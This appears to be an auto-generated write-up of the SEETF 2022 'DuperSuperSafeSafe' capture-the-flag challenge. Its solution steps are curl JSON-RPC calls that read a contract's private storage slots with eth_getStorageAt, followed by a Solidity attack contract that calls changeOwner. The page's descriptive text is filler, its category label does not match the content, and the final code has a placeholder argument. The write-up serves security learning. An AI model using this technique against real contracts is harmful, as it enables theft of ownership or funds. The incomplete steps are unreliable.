# DuperSuperSafeSafe - Solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA61192C5A67476A`
> Repository: Social-Engineering-Experts/SEETF-2022-Public
> Original path: smart-contracts/solve/DuperSuperSafeSafeSolve/solve.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/smart-contracts/solve/DuperSuperSafeSafeSolve/solve.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** SEETF 2022 Public
**Difficulty:** 

## Description

Public seetf 2022 public write-up for DuperSuperSafeSafe - Solution.

## Concept

Public seetf 2022 public write-up for DuperSuperSafeSafe - Solution.

## Objective

Reproduce the documented solution for DuperSuperSafeSafe - Solution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
curl --location --request POST 'awesome.chall.seetf.sg:40002/' \
--header 'Content-Type: application/json' \
--data-raw '{
	"jsonrpc":"2.0",
	"method": "eth_getStorageAt",
	"params": [
		"0x0E161f71f41baF3883a2CE0fe04cbaddb5259791",
		"0x2",
		"latest"
	],
	"id": 1
}'
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl --location --request POST 'awesome.chall.seetf.sg:40002/' \
--header 'Content-Type: application/json' \
--data-raw '{
	"jsonrpc":"2.0",
	"method": "eth_getStorageAt",
	"params": [
		"0x0E161f71f41baF3883a2CE0fe04cbaddb5259791",
		"0xa6eef7e35abe7026729641147f7915573c7e97b47efa546f5f6e3230263bcb49",
		"latest"
	],
	"id": 1
}'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl --location --request POST 'awesome.chall.seetf.sg:40002/' \
--header 'Content-Type: application/json' \
--data-raw '{
	"jsonrpc":"2.0",
	"method": "eth_getStorageAt",
	"params": [
		"0x0E161f71f41baF3883a2CE0fe04cbaddb5259791",
		"0xcc69885fda6bcc1a4ace058b4a62bf5e179ea78fd58a1ccd71c22cc9b688792f",
		"latest"
	],
	"id": 1
}'
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```javascript
contract DSSSAttack {

    DuperSuperSafeSafe dsss;

    constructor() {
        dsss = DuperSuperSafeSafe(payable(0x0E161f71f41baF3883a2CE0fe04cbaddb5259791));
        dsss.changeOwner([address]);
    }
}
```

## Source

- Repository: `Social-Engineering-Experts/SEETF-2022-Public`
- Path: `smart-contracts/solve/DuperSuperSafeSafeSolve/solve.md`
- Commit: `68714374f3d316a6cb89357e8149f85a89c2c78c`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2022-Public/blob/68714374f3d316a6cb89357e8149f85a89c2c78c/smart-contracts/solve/DuperSuperSafeSafeSolve/solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
